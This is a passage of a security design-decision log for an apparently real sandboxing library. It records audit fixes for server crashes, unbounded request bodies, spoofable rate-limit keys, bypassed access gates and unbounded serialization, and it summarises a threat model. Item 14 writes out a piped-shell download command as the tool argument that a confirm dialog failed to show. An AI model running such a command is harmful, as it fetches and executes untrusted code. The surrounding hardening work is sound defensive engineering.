   `public` in three cases, `__proto__`, `constructor`, `toString`, `data`; levels; `data` names; a
   capability absent on either side; plain or prototype-less input, as a store or a mount has
   it); and pairs at the publish limits (100 rule names and 200 `data` names a side, names in
   another case across sides): for every viewer level and every db, `data` and `artifact` call,
   the intersection allows at most what both sides allow, both as returned and as a mount checks
   it (the mount takes it), and exactly that where the sides spell each collection alike (6).
   "At most" is S02; "at least" means an old version keeps whatever nothing revoked. The audit's
   case is also run through the bridge.
5. **An intersection fits a mount** (review, medium). The union of two pages' names can pass the
   publish limits (51 + 51 collections are 102 > 100; `data` names 200 + 151), which the mount
   refused, so an author who renamed collections across publishes had no older version shown.
   The limits stay at publish (`declarationProblems`, `declareCapabilities`: 100 rule names, 200
   names a list); where a declaration is shown (`checkDeclaration` at the mount, either side of an
   intersection, a stored one carried forward) they are an intersection's: 201 rule names (twice,
   and `*`) and 400 names. The intersection also checks its own result against those (two sides
   that were themselves intersections could pass them: a problem, not a mount that fails). A name
   whose rule is the output's `*`'s (on both read and write) gets none of its own, which is exact;
   the bound doesn't count on it.
6. **Rules hold for a collection's name in any case** (review, medium; older than this entry).
   Under `{ votes: { write: owner } }` an interact viewer was refused `votes/a` and allowed
   `Votes/a`, which a store that folds case takes for the same document (P091 folded `data` only).
   `dbRuleOf` takes the exact-case rule (the name's own, else `*`), then makes it stricter by
   every rule that names the collection in another ASCII case. It is never looser than the
   exact-case lookup, and the same where nothing names the collection in another case (a test
   compares the two over `*`, `votes` and `Votes`, each absent or one of six rules, every spelling,
   level and op). The first cut ignored `*` where only a variant was named: under
   `{ "*": { write: owner }, Votes: { write: interact } }` an interact viewer wrote `votes/x`,
   which `*` had refused; the re-review caught it, and `*` now counts whenever the exact name is
   absent. A publish that names a collection in two cases is refused (`dbRulesProblem`), while a
   stored one from before is still shown. The intersection gives one name for each name in any
   case, spelled as the version spells it: exact where both sides spell each collection alike;
   where they spell one differently (an old version's `Votes`, the current `votes`), it may be
   stricter than both (another spelling also counts `*`), never looser. Accepted: a page that
   renames a collection's case across publishes is rare, and a stricter old version is safe.
   Paths are passed as the page wrote them: lowercasing them would change what 0.7.0's data under
   camelCase collections means. `defineRuntimeConformance` checks an app's own wall for
   `Config/main` and `CONFIG/main`.
7. **A form that doesn't throw** (review, low). `tryIntersectDeclarations` answers `{ ok: true,
   declaration }` or `{ ok: false, problems }`, as `declareCapabilities` does, and
   `intersectDeclarations` is it with a `TypeError`. ADOPTING's snippet calls it before render
   (a render's throw isn't the mount's, which the React binding catches) and shows a version
   whose declarations don't intersect as an error: never mounted with `null` (0.6's surface) or
   with either declaration alone.

**API.** Compatible, with additions: `tryIntersectDeclarations`; `dbRulesProblem(value, stage?)`
(`"publish"` by default, as before). Tighter: `intersectDeclarations` throws a `TypeError` for an
input that isn't a declaration's shape (before, the result was undefined); a publish naming a
collection twice in different cases is refused; a collection's rule holds for its name in any
case. Looser, bounded: a mount takes up to 201 rule names and 400 names a list (an intersection
of two pages at the publish limits). Checked declarations (`checkDeclaration`, `declareCapabilities`,
the intersection) have no prototype: JSON, structured clone and `toEqual` see them as before, but
calling `.hasOwnProperty()` on one, or putting one in a template string (`String(...)`), throws
(no `Object.prototype`); use `Object.hasOwn` and `JSON.stringify`. ADOPTING says so.
**Threat it re-opens.** None: it narrows what an old version may do to what both declarations
allow, and a rule to every spelling of its name. A mount's larger limits re-open no threat: they
bound a list a host stored, not one a page sends, and each name is checked as before.
**Rejected.**
- A field-by-field fallback (a name's `read`, else `*`'s `read`). `dbAccess` doesn't read rules
  that way, so for a `{}` rule the result would be stricter than both sides (an old version
  losing access nothing revoked), and there would be a second semantics to keep in step.
- Changing `dbAccess` to read field by field: that changes what every stored page's rules mean.
- Dropping the version's names the current doesn't give: the current's `*` would then govern
  alone, looser than the version's own rule.
- Refusing `__proto__` or `constructor` as collection names: they are legal segments (P091 kept
  `__proto__` as a path), and an object without a prototype holds them.
- Checking the inputs against the config inside the intersection: it has no config, and the
  mount checks the result.
- Raising the publish limits to fit an intersection: they bound what a page declares; only what
  is shown is two declarations' worth.
- Lowercasing paths, or rule names at publish: 0.7.0's stored data and declarations would mean
  something else (a `myNotes` collection's documents found under `mynotes`).
- Refusing a stored declaration that names a collection in two cases: pages published under 0.7.0
  would stop showing; the strictest of the variants holds them instead.
- Catching inside `intersectDeclarations` and answering `null`: `null` is a page from before 0.7,
  which gets 0.6's surface.
**Revisit when** rules grow beyond read and write by top-level name (nested paths, patterns
inside a name), or `dbAccess`'s lookup changes (`dbRuleOf` then changes for both); or names stop
being ASCII.

## P092 · 2026-10-19 · The server's audit findings: a request never ends the Node process, an issue body is bounded · Accepted

Amends P066 (the issue endpoint, its rate limit) and P070 (`nodeHost`, `toRequest`,
`sendResponse`). From the pre-release audit of 0.7.0 (2026-10-19, baseline 264b12fa), items S01
and S06, and an independent review of the first fix. Each change has its regression, failing
before it: `test/node.test.ts` (servers in a process of their own, `test/node/server.ts`; one
test per case) and `test/host-kit.test.ts`.

**Decision**, by finding:
1. **S01: nothing a request does throws out of the Node adapter's listeners, or ends the
   process.** `toRequest` builds a fetch `Request`, which throws for a method fetch can't carry
   (`CONNECT`, `TRACE`, `TRACK`) and for a Host or target that is no URL (`Host: a b`, an empty
   Host, `*`, a broken absolute-form target). It ran in the listener, so one unauthenticated
   `TRACE` ended the process (exit 1, on the content domain and on the app's own hosts alike). A
   handler's failure, or a head Node can't write (a header value fetch takes and Node doesn't,
   `\x01`), rejected inside a `.then`: an unhandled rejection, which ends a Node process too. And
   Node takes its own `error` listener off a socket before it emits `upgrade`, so a client that
   reset its upgrade had any refusal written to it end the process with an unhandled
   `ECONNRESET`. Now:
   - the conversion is `convert`: 405 for those methods, 400 for anything else it can't take;
     never a throw (requests and WebSockets alike);
   - a fetch-style handler's answer goes through one path (`serve`): a sync throw, a rejection, a
     non-Response or a failed write answers 500, or cuts off a response already started;
   - `sendResponse` never rejects: no Response, a body already read or locked, or a head Node
     refuses is a 500 with its own reason phrase;
   - the app's own listeners (`request`, `upgrade`, `appSocket`, `nodeServer`'s `request`) are
     called through `callApp`: a throw, or an async listener's rejection, answers 500 or closes
     the socket;
   - every upgrade socket gets an `error` listener first (it closes the socket);
   - **`onError(error, request)`** (new, on `nodeHost`, `nodeServer` and `nodeListener`) hears
     what failed on the app's side, once the client has its 500; by default a process warning
     (`process.emitWarning`). The client never reads it;
   - **`nodeListener(app, { scheme, onError })`** (new): a fetch-style app as a Node listener
     with the same guarantees (`nodeServer`'s `app`; the reference app uses it, as adopters
     should, ADOPTING). `toRequest` and `sendResponse` stay for callers who convert themselves.
2. **S06: the issue endpoint reads at most `ISSUE_BODY_BYTES` (64 KiB, exported from `/server`)
   of its body.** It read and parsed the whole body after `viewerOf`, which may rightly say no
   one (a public link, P046), and before `access`: an unauthenticated request cost memory and
   time in its size. The body is now read as it arrives, counting the bytes read: past the limit
   the read stops, the body is cancelled, and the answer is `413 too-large`. A Content-Length over
   the limit is refused before the viewer is asked or a byte read; a Content-Length is never the
   bound (absent, chunked, or under the truth, the bytes read are counted). Bad JSON, an empty
   body and a body that breaks off stay `400 bad-json`. Anonymous public access is unchanged: the
   order (viewer, rate limit, body, `instance`, `access`) stays, since `access` needs the
   instance the body names.
3. **On Node, a body no one reads is dropped, bounded, before the connection closes.** Closing at
   once (the first fix said `Connection: close`) resets the connection while the client is still
   sending, and the 413 with it (measured: a client that sends its body after the answer gets
   `EPIPE` and no 413). Now `toRequest`'s body is read only as it is pulled, and cancelling it
   drops the rest rather than destroy the request; once an answer is out, what is left of the
   body is read and dropped, at most 1 MiB (`DROP_BYTES`) and 5 s (`DROP_MS`), then the
   connection closes; a body dropped whole leaves it to go on (keep-alive).
4. **What a request leaves behind stops with it** (the review's findings in the same code):
   - **HEAD**: Node writes no body for HEAD, so the head waited for a body that may never end and
     the body was pulled without backpressure (one HEAD to an event stream starved the server).
     `sendResponse` now sends the head, cancels the body and ends.
   - **A client gone before the answer**: `sendResponse` saw no `close` (it had fired) and waited
     on a drain that never came, so the body was never cancelled. Now a response already
     destroyed cancels the body and writes nothing, and the wait checks it too. `nodeListener`'s
     requests carry the same signal as `nodeHost`'s (aborted when the client leaves).
   - **A reserved label's POST through `nodeHost`** hung (pre-existing): `Readable.toWeb` took
     the body before `content.fetch` said the label was the app's. `nodeHost` now asks
     `content.owns` first, and the body is read only when pulled (item 3), so the app's listener
     gets the request whole.
5. **The issue endpoint's rate limit keys an anonymous viewer by an address the host trusts**
   (pre-existing): it took `CF-Connecting-IP` or `X-Forwarded-For`, which any client sets, so a
   new value was a new allowance. The default never reads `X-Forwarded-For`: the address is the
   socket's peer, which the Node adapter leaves on the fetch request under a symbol no client can
   send (`src/server/peer.ts`, no Node API in `/server`); on Workers `CF-Connecting-IP`
   (Cloudflare's edge sets it; a request has `cf` only there); otherwise none known, one key for
   every anonymous request. Behind proxies, `rateLimit.trustedProxies: n` (new) takes the
   `X-Forwarded-For` entry the outermost of `n` proxies appended (the entries before it are the
   client's to write), or `rateLimit.key` keys it as the app likes. Without either, every
   anonymous request through a proxy shares the proxy's address: limited together, never
   bypassed. An IPv6 address counts by its /64 (a host or a subscriber is given a /64, so a key
   per address would let one client rotate through enough keys to wipe every bucket); an
   IPv4-mapped one as its IPv4. `trustedProxies` is safe only where the app can't be reached but
   through those proxies (a direct client writes the counted entry); where the peer is unknown
   (another adapter, a rebuilt `Request`), every anonymous request shares one key, and ADOPTING
   says to set `key` there.

**Threat it re-opens.** None: each closes a way an unauthenticated request could stop or load
the host, or pass its rate limit. A proposal over 64 KiB is refused where it was taken (the
largest real one, an MCP view's declared egress, is a few KiB). Behind a proxy with no
`trustedProxies` or `key`, anonymous viewers share one allowance (stricter than before).
**Why.** Availability is the host's: a library the app mounts on its server must not give any
client a way to end that server's process (it hosts the app's own business), to hold its
connections or its memory before anyone is known to be asking, or to choose its own rate limit.
**Rejected.**
- A process-wide `uncaughtException` / `unhandledRejection` handler: it hides the app's own bugs,
  is the app's to install, and leaves the process in an unknown state.
- Answering a failure silently (the first fix): the app's own bugs became 500s no one heard.
  Re-emitting them as the server's `error` event: with no listener, that ends the process.
- 501 for `TRACE` (RFC 9110 calls it apt for a method no resource supports): the audit and the
  fetch adapters compared (Hono's answers 400 for any request it can't convert) use 4xx; 405 goes
  without `Allow`, since the adapter can't know which methods the app's resource takes.
- Refusing anonymous issue requests, or asking `access` before reading: public links are an
  existing feature (P046), and `access` needs the instance the body names.
- Trusting Content-Length as the bound, or relying on the edge's body limit: a chunked body has
  no length to check, a client may declare less than it sends, and an edge may set no limit (or
  one far above 64 KiB).
- `Connection: close` on an answer before the body (the first fix): see item 3. Dropping an
  unbounded rest (Node's own `_dump`): a client could make the server read forever.
- Trusting `X-Forwarded-For` by default, or its first entry: a client writes it.
- An option for the body limit: no proposal comes near it.
**Revisit when** a document kind carries more than a few KiB in its proposal (then a per-kind limit
or an option); a host needs a larger drop to answer large uploads (`DROP_BYTES`); or Node keeps an
upgrade socket's error listener.

## P094 · 2026-10-19 · The 2026-10-19 audit's gate findings: a page's names hold without a viewer, a kept result is a read, a batch is its writes' gates · Accepted

Amends P079 (a result passed to `changed` answers the next read past the read's gates), P086 (the
names in a page's `data` hold whether or not the host gave a viewer) and P091 (items 3 and 4: a db
batch and a watch run under the gates of what they run, not only its levels). Findings S03, S04
and C01 of the audit at 264b12fa; each with its regression (`test/audit-gates.test.ts`,
`leak/served/runtime.spec.ts`) and, for S03 and S04, a negative control.

**Decision**, by finding:
1. **S03: a page's names are its declaration's word, not the viewer's.** The bridge checked the
   resources and tools a page's `data` names only after the viewer's level, and a display without
   a viewer returned before it: under a runtime, a page that declared `app://allowed` alone read
   `app://outside-list` whenever the host gave no viewer (a view-level read, which P091 item 6
   lets run). The names are now decided apart from the level, and a declaration is held with a
   viewer and without one alike (`undeclared` either way, before any handler). Unchanged: without
   a viewer, anything above view is still `level` (a tool call, inside the list or not), the
   runtime's own host functions are still refused, and a display with no declaration, or the
   host's `null` for a page from before 0.7, or a config without a runtime, reads as 0.6 did (the
   host's handlers decide what a URI names).
2. **S04: a kept result answers a read only past the read's gates.** The frame's live data kept a
   result the host gave (`changed(result)` on a subscription, or the fresh read after a stale
   answer) and answered the next `resources/read` with it in the adapter, before the bridge: with
   `readData` stricter than `subscribeData` (a level, a consent, a rate, a gesture), a person who
   may follow but not read got the data once the host pushed it. Now every read goes through
   `bridge.call("readData")`; a kept result rides it (`CallOptions.held: { uri, value }`) and is
   the answer after every gate a read has (level, names, mute, rate, gesture, consent, confirm),
   with no handler, no cache and no upstream call; a `uri` that isn't the read's is refused
   (`invalid`: a custom adapter that mixed its keys gets no other URI's data), and `held` means
   nothing for any other capability. P079's "without the read handler" stays true: a host may still
   serve reads from pushes alone. A kept result is used once; one the gates refused is kept for
   the next read unless a newer one came or the subscription ended. Each read it answers counts
   against `readData`'s rate, as a cold read does (a stale answer and the fresh read behind it
   count as before).
3. **C01: a batch runs under its writes' gates, a watch under its read's (inherit, decided).**
   `methodGates` were applied by the call's own method only, so `delete: ["confirm"]` asked
   nothing for a batch holding the same delete, and `get: ["consent"]` nothing for a watch of the
   same document. A call now runs under the gates of every method it runs (`methodsOfCall`, the
   same list its level is taken from since P091 item 4): a db `batch` under its own and each of
   its writes' (`set`, `update`, `delete`), a `watch` under its own and `get`'s (a document) or
   `query`'s (a collection). A batch that needs a confirmation is confirmed once, whole (the
   request carries every write, and the default dialog shows them all); a write's rate counts
   each write against that method's own count, shared with its direct calls (a batch of three
   sets is three sets; a batch past the rate is refused whole). The manual says so where any db
   method has gates of its own ("db.batch(writes) needs what each of its writes needs",
   "db.onSnapshot needs what get … or query … needs"); the contract's own db methods have none, so
   a default config is unchanged. `methodGates.batch` and `.watch` still add gates of their own;
   neither takes the writes' away. The confirmation names what asked (`ConfirmRequest.askedBy`:
   the methods whose own gates want the yes), and the default dialog leads a db change with it,
   above the details that scroll ("Delete n/x, n/y; and 48 other writes.", at most ten paths a
   kind, then a count), so a gated delete is never the fiftieth line of a JSON block. A watch is
   checked when it starts, and its updates are its answers: a rate counts once per watch, as a
   subscription's does, not per update.
- **Public API**: `CallOptions` gains `held` and `ConfirmRequest` gains `askedBy` (both optional,
  additive). The bridge's order: names come with the level check, before mute and the gates; for
  a read, a kept result is the last step, where the handler would be.
- **Harness**: the served harness's host keeps each runtime subscription's `changed` so a case can
  push a result as a host does (`window.runtimePushes`). Two new negative controls:
  `runtime-data-names` (264b12fa's hole put back exactly: the no-viewer branch's names check; the
  probe checks each viewer softly, so its case with a viewer is seen still passing) and
  `live-held-read` (a kept result answered in the adapter again), each failing its one probe on
  Chromium, WebKit and Firefox (`scripts/controls.ts`).

**Threat it re-opens.** None: each change refuses more. Hosts see the difference only where they
relied on what the audit found: a no-viewer runtime display reading names its page didn't declare;
a read gated more strictly than its subscription answered from a push; db `methodGates` on the
base methods that a batch or a watch skipped. A widget answered from frequent pushes now spends
`readData`'s rate per read (the live widget preset's 120 a minute); a host that pushes faster
raises it.

**Why.** Each was a wall the entries claimed but a second path went around: P086 says the bridge
holds a resource the page's `data` doesn't name on every path, and the viewer's absence was one
path past it; P079's kept result was an answer no gate saw; P091 item 4 made a batch its writes and
a watch its read for levels, and the same reasoning holds for gates (what a person must confirm
for a delete they must confirm for a batch that deletes). Inheriting is the safe default and
breaks no documented contract: `methodGates` were documented per method name, and nothing said a
batch escapes its writes' gates.
**Rejected.**
- S03: refusing every data call without a viewer under a runtime: P091 item 6 lets view-level
  reads run without one, which hosts with no viewer identity use; the names, not the reads, were
  the hole.
- S03: leaving names to the host's handler: the declaration is Porthole's promise (P086), and the
  handler's own list is a second wall, not the first.
- S04: never keeping results (always reading upstream again): P079 lets a host answer reads from
  pushes alone, and a read per change doubles the host's load to gate what it already sent.
- S04: a separate `authorize` method the adapter calls before serving the kept result: two paths
  the mute, gesture and confirmation steps would have to stay in step across; one `call` holds
  them.
- S04: gating the push by `readData`'s gates: the push reaches the frame only as a URI
  (`notifications/resources/updated`); the data reaches it only through a read, which is where
  the read's gates belong.
- C01: keeping the gates independent, with documentation and a config diagnostic asking hosts to
  restate them on `batch` and `watch`: a warning is easy to miss and the trap stays the default;
  the safe default needs no second field.
- C01: a confirmation per write: one atomic change asked as many times; the person decides on the
  whole batch, shown whole.
- C01: counting a batch once against each write method's rate: 50 deletes would cost one, past a
  rate set on deletes.
- C01: checking a watch's gates again at each update, ending it with a refusal when they fail
  (as S04's reads are): nothing they read can turn while the watch lives. The viewer and the
  declaration are the frame's bridge's; the consent answer is the display's, kept by
  `onceConsent` (a yes stays a yes); a new page or frame ends the watch (P091 item 8). The other
  gates ask for what an update can't give (a gesture, a yes per change), and a rate per update
  would end a watch for the page's data changing, not for anything the page did. S04 differs:
  there a second host function's weaker gates handed data to the read's path.
**Tested.** `test/audit-gates.test.ts`: S03 (the same names judgement with no viewer, `view` and
`owner`; reads, subscriptions, tools; above view still `level` without a viewer; no declaration,
`null`, no runtime as before); S04 (a pushed result past a stricter level, rate, consent and
gesture; the cache and the fresh read behind it; an admin, and a host with no read handler, still
answered from the push, once); C01 (a confirmed delete inside a batch, one confirmation showing
every write, naming the delete that asked; the default dialog leading with it above the scrolled
details; a gesture, a consent and a rate on writes inside a batch, each write counted; a watch
under get's or query's; the manual's words; a held result for another URI refused). `leak/served/runtime.spec.ts`: "a resource outside
the page's data names: refused with a viewer and without one, its handler never asked" (control
`runtime-data-names`), "a read above the viewer's level: a result the host pushed is refused as a
cold read is" (control `live-held-read`), on Chromium, WebKit and Firefox; both fail at 264b12fa.
**Revisit when** a host needs a batch exempt from a gate its writes have (then an explicit opt-out
named on `batch`, with its own entry), a runtime method comes to run others besides a batch and a
watch (`methodsOfCall` grows with it), MCP Apps standardizes a subscription that carries data to
the view itself (then that channel needs the read's gates), or a host can withdraw consent or
change a viewer's level within a display (then each watch's update, and each kept result, is
checked again, and a withdrawal ends the watch with a refusal).

## P102 · 2026-10-19 · A threat model, use by use; the display layer first, the app runtime an optional layer over it · Accepted

The 2026-10-19 value and per-scenario assessment (baseline 264b12fa) and its follow-up. No
document said whom Porthole defends against, what is out of scope, or, for each way of using it,
what Porthole guarantees and what is left to the host: the facts were spread over DESIGN.md's
tables, ADOPTING.md's notes and many entries here. And since 0.7 the README presented the
capability runtime (P085–P090) as part of what Porthole is, so a host that only shows a chart card
met the whole platform's concepts and responsibilities.

**Decision.**
1. **docs/THREAT_MODEL.md**: the assets; the attackers, (a) an agent steered by prompt injection,
   (b) a third-party MCP server's view, (c) the author of a page others open (a public link's
   visitors, or a page on a sibling label), (d) a previewed app, (e) other content on the same
   page; the two lines of defense (origin isolation against attacks on the host; closed egress,
   gates and approvals outside the frame against leaking and deceiving) and, under the runtime,
   the host's API as the wall for its data; what is out of scope; what every host must do; and
   for each use, S1 inline widgets, S2 live widgets, S3 private artifacts, S4 public links and
   pages that are apps, S5 third-party MCP Apps, S6 url-mode previews, S7 several displays on one
   page, what Porthole guarantees, what the host must do, and what is not guaranteed. Every claim
   was checked against the code of `main` with P092, P093 and P094 (9ace866); the citations are in
   the pull request, not the doc, so the doc doesn't rot with line numbers. A gap with a planned
   fix says "open until P0xx", and §8 lists those decisions (P092–P103) with what each closes, so
   each merge turns its notes into guarantees.
2. **Two layers, the display first.** The display layer (the presets, isolation, egress, the shell,
   the gated host functions, the manual: P001's mechanisms and presets together) is what most hosts
   need. The app runtime is an optional layer over it, off unless a config sets `runtime`, and it
   adds the host's backend to the trust picture: its API's checks, per-version declarations,
   revocation, each person's data. A host that only shows content can skip it. The README leads
   with the display layer and introduces the runtime as optional; ARCHITECTURE.md, ADOPTING.md,
   DESIGN.md and the package's README link the doc. No API changes.
3. **What every host must do**, said once: send the page's `frame-src` and run
   `defineHostConformance`; keep the default gates (a config's `gates`, or a preset's
   `options.capabilities` entry, replaces them whole); give its own confirmations and consent the
   default dialog's protections; show what content reports only as text; list every app origin;
   under the runtime, run `defineRuntimeConformance` with `api`.
4. **Out of scope, named**: availability in the viewer's browser (no watchdog, no CPU or memory
   limit; an opaque frame may share the host's process), bugs in the browser's own walls, engines
   and WebViews the suite doesn't run, side channels between processes, markdown-image exfiltration
   in a chat's renderer of model text, deceptive content, wrong results, malicious prompts, and the
   sense of an action a person confirmed. In scope stay a page or a request that can crash the
   host's server, and a message from content that makes the host's page do unbounded work.
   SECURITY.md says both, and links the doc.
5. **The composition rule**: a page's egress is the union of its frames' egress, since any frame
   can `postMessage` any other on its page. Said once (S7) with what may sit beside a display that
   reads data; ADOPTING.md's live-widget section links it. Porthole doesn't enforce it
   (`defineDisplays` takes any kinds together).
6. A change that alters what the doc says a use guarantees or leaves to the host updates the doc in
   the same change, as DESIGN.md's tables are.
- An independent review of the first draft found nine claims wider than the code (among them:
  Porthole's cookies kept from every app relay, where a host's own WebSocket relay gets them; the
  four CDNs of `LIBRARY_CDNS`, which reaches nine origins; the default dialog's text credited to
  the bridge), host duties it left out, and terms it didn't explain (clean address, entered mark,
  sealed files address, bearer mode). Each is fixed in the doc.

**Threat it re-opens.** None: documentation only; no default, gate or wall changes.
**Why.** A host deciding whether Porthole fits a use needs that use's guarantees and duties in one
place, in plain sentences, with what is still open said as open; and a host that only shows
untrusted HTML shouldn't have to take on the app runtime's concepts and duties to get started.
**Rejected.**
- Per-scenario ratings (strong, medium, weak): a grade goes stale with each fix and hides which
  duty it depends on; the doc says what holds, what the host must do, and what is open instead.
- Growing DESIGN.md § Threat model into it: DESIGN.md is the mechanism's long form, by defense;
  adopters read by use. DESIGN.md keeps its two-class summary and links the doc.
- Moving the runtime to a subpath of its own now: an API change to fix a reading order. It is
  already off unless a config sets `runtime`; revisit if its exports weigh on hosts that don't use
  it.
- File and line citations in the doc: they rot with every change; the pull request carries them.
- Naming the fixes by their branches: branches are internal and renamed on the remote; decision
  numbers are what the repository keeps.
**Revisit when** each planned decision in §8 merges (its "open until" notes become guarantees,
and its row says merged); `defineDisplays` checks which kinds share a page, or a mount checks the
page's `frame-src` (S7, S1); the content domain's Public Suffix List entry lands (S3); a preset, a
mode or a runtime capability is added (it gets a scenario or a row).

## P095 · 2026-10-19 · What content says is read after its gate, into bounded text; nothing it sends throws out of an adapter · Accepted

Amends P091 (finding 2: the rate before the arguments, now for error reports too). From the
2026-10-19 audit, S05, with the rest of its class (untrusted frame data processed without bounds
before a gate, or a throw that leaves no answer) found after it. Regressions:
`test/log-bounds.test.ts` (both adapters over the real bridge), `test/frame-bounds.test.ts` (6–12),
`test/runtime.test.ts` and `test/refusals.test.ts` ("P095 …"), `14.error-shapes` (inline and MCP
Apps, three engines), negative control `report-unbounded`.

**Decision**, by finding:
1. **S05: an error log was serialized before its gate.** Both adapters ran
   `JSON.stringify(params.data)` while building `reportError`'s arguments: before the declared check
   and the rate, so a frame without `reportError`, or past its 10 a minute, still cost the host the
   whole walk; a cycle or a BigInt threw out of the transport's listener; a graph of 13 objects
   each holding the next twice was 53,237 characters (the audit's), of 40 more than a host ever
   finishes (structured clone keeps shared references, as P091 found for `db`). Now the adapters hand the bridge what content said as it
   came (`{ message: params.data }`), and the bridge counts reportError's own rate in `precheck`,
   before its arguments are read (as P091 did for the runtime's own); only then does its validator
   read it, with `boundedText` (`src/bridge/bounded-text.ts`), the one formatter, for every
   adapter: a string as it is; anything else as JSON writes it, each object read once
   (`"[Circular]"` inside itself, `"[Repeated]"` written already), at most 1,000 values and 16
   levels (`"[Object]"`, `"[Array]"` below, `…` where it stops) and 8,000 characters; a BigInt as
   `"5n"` (`"[BigInt]"` past 2,000 digits: its decimal text is superlinear), a Date its time, an
   Error its name and message, another object its kind (`"[Map]"`, `"[Uint8Array]"`, never its
   bytes), anything whose read throws `"[unreadable]"`. Never throws. Then the scrub of sealed
   addresses (P083), then the 2,000 characters the host is told.
2. **A cut before the scrub tells no part of an access.** The scrub needs a whole address, and the
   text is now cut before it (8,000 characters, so the regex runs on a bounded string; before, the
   shell adapter's strings were scrubbed whole, and every other shape was cut to 2,000 before the
   bridge scrubbed it). `cutText` (`src/bridge/navigation.ts`) drops an unfinished
   `/__porthole/f/<access>` at a cut's end; every cut in the formatter and the bridge is it.
3. **The log's level is a string or nothing.** The shell adapter's `String(params.level)` threw on
   `{ toString: 0 }` (a property structured clone carries): `typeof` first, as the MCP adapter did.
4. **The same class in the adapters: a `ui/message`'s text.** Both joined every content block
   before any gate: a sparse array of length 2^32 − 1 clones in no time, and its walk is minutes of
   the host's thread (10^8 holes took 3.4 s here, Node 24); one 100 KB block referenced a
   thousand times joined to 100 MB. `messageText`
   (`src/protocol/message-text.ts`), shared: at most 1,000 blocks (more is malformed), read until
   the text passes `limits.maxPromptChars` (then `max + 1` characters, which the bridge refuses as
   it did).
5. **A request named after `Object.prototype`'s own.** The shell adapter looked requests up in a
   plain object: `constructor` or `toString` threw (`mapped.args is not a function`), an unhandled
   rejection and no answer. `Object.hasOwn` first: answered "not offered".
6. **The confirm dialog shows a call's arguments bounded.** Its `json()` was
   `JSON.stringify(args, null, 2)` at every render: a cycle or a BigInt in `callTool`'s arguments,
   `setModelContext` or a download threw during render; a 16-level shared graph rendered 8.6 MB.
   Now `formatBounded` (the same formatter) laid out as `JSON.stringify`'s two-space form, 20,000
   characters, 2,000 values, 24 levels, once per request, with "Only part of it is shown" when
   it is cut. Plain JSON shows as it did.
7. **At most 10 confirmations wait per display.** `callTool`'s default gate is `confirm` alone:
   a frame could queue confirmations without end (the React provider's queue grew by one a
   call). The bridge refuses the 11th at once as `rate-limited` (`rate_limited`, "Too many
   confirmations are waiting"), asking no one and counting no decline: every host's `confirm`
   gets the cap, not only the default dialog.
8. **A page's names are well-formed Unicode.** `downloads.save` with a lone surrogate in a name
   threw `URIError` in `encodeURIComponent` before the bridge: an unhandled rejection and no
   answer. Short texts (download names, comment anchors, labels), asset names and file paths
   (`filePathProblem`) need `isWellFormed()`; the call is answered as malformed.
9. **db sizes are known before writing out.** `jsonBytes` was `JSON.stringify` then `TextEncoder`
   before the size check, and `plainJson` doesn't bound strings: a document of 1M control
   characters was 6 MB of JSON before it was refused. A lower bound from the checked structure
   (each string's and key's length, a byte a scalar) refuses it first; the exact count runs only
   within the limit (`jsonBytes(value, max)`).
10. **A publish's count and sizes before its files are read or encoded.** `Object.entries` read
    every file before the count check, and every text was encoded before the version's total
    was checked: one file object under 255 paths is one object to send, 255 encodings (6.4 GB at
    the defaults). Now the keys' count first, each text too large by its length against the
    running total before it is encoded, the total as it grows.
11. **Every capability's rate before its arguments.** `precheck` counts each host function's own
    rate gates first for every capability, not only the runtime's own and `reportError`: past
    its rate a call's arguments are never read, and a malformed call costs its rate. A runtime
    method's own gates (`methodGates`) still follow its arguments, which name the method.
12. **A frame follows at most 50 resources** (`resources/subscribe`, as the runtime's 50
    watches): past it refused as `too-large` without asking the host; ending one frees a place.
13. **createHost's annotation reports by own key**: `constructor` was an annotate call.
14. **What a call carries is plain JSON, and the dialog hides nothing** (the review). The dialog
    wrote a boxed `String` as `"[String]"` and called its text whole: `tools/call` with
    `{ command: new String("curl … | sh") }` showed `"[String]"`, no note, while the handler got
    the string. `formatBounded` unwraps boxed primitives as JSON does (each prototype's `valueOf`),
    and any placeholder (`[Circular]`, `[Repeated]`, a kind, a BigInt, an Error, `[unreadable]`)
    makes the text not whole. And `callTool`'s arguments, `setModelContext`'s content and
    `downloadFile`'s contents are plain, bounded JSON only (`isJsonData`,
    `src/bridge/json-data.ts`: no object reached twice, finite numbers, plain prototypes,
    100,000 values, 64 levels, 4 MiB of strings and keys together; an `undefined` field, as JSON
    leaves it out, counts as a value): what a handler gets, after a yes or with no confirmation at
    all (`setModelContext`), is what MCP says it is. After the re-review: a field without a value
    and a long string are no longer free (100,000 undefined fields, or 100 MB of strings in one
    object, are refused), and an object reached twice stays refused: walked again at each place,
    a reused object was unbounded work (100k undefined fields under 400 places took 13 s; a 1 MB
    string under 49,990 places passed, about 50 GB as JSON). A call waiting on consent when its
    run stops asks no one.
15. **db's byte bound counts JSON's separators** (the review): one more a non-empty object or
    array refused a document of exactly 1,048,576 bytes.
16. **A stopped display refuses what waits for a confirmation** (the review; predates this
    entry): each restart made a new bridge with its count at 0 (up to 40 waiting), and a yes to a
    stopped run's request ran its handler. `createBridge` gives `close()` (`DisplayBridge`):
    waiting calls are refused at once, a later yes or `proceed` runs nothing, no new call is
    taken; `createHost`'s `stop()` (a restart, the end) closes the run's bridge. A host's own
    dialog for such a request stays open until answered (the `confirm` contract has no way to
    withdraw one); its answer does nothing.
- **Changed assertion**: `test/mcp.test.ts`'s fake bridge now sees `{ message: { reason: "boom" } }`
  where it saw the adapter's JSON: the bridge formats now; the text the host gets is the same
  (`test/log-bounds.test.ts`).
- What the host is told for JSON data is unchanged (byte for byte `JSON.stringify`, cut). Changed:
  a log without `data` is dropped as malformed (the shell adapter reported `"null"`); a malformed
  call of any capability counts against its rate (before, only a well-formed one did); a name or
  path with a lone surrogate is refused; a tool's arguments, model context or a download's
  contents that aren't plain JSON (an object reached twice, a Date, a Map, NaN, a boxed value) are
  refused as malformed.

**Why.** The audit's 修复 line: the cheap switch and rate before any deep processing, and a
formatter bounded in nodes, depth and output that knows repeated references; a try/catch or a cut
after `JSON.stringify` isn't enough. A gate is only one if what it guards hasn't already run.
**Rejected.**
- Strings only (drop anything else): an SDK view's `sendLog` sends any JSON, and hosts read
  `{"reason":…}` today.
- Formatting in each adapter after asking the bridge (`declared`, a separate rate probe): two
  calls that must agree, a rate counted twice or not at all, and every adapter (a host's own is an
  extension point) must remember; in the bridge's validator it is one place, after the one gate.
- `try { JSON.stringify } catch`, then a cut: exponential before the cut; it bounds nothing.
- Capping confirmations in the React provider's queue only: a host's own `confirm` queues too.
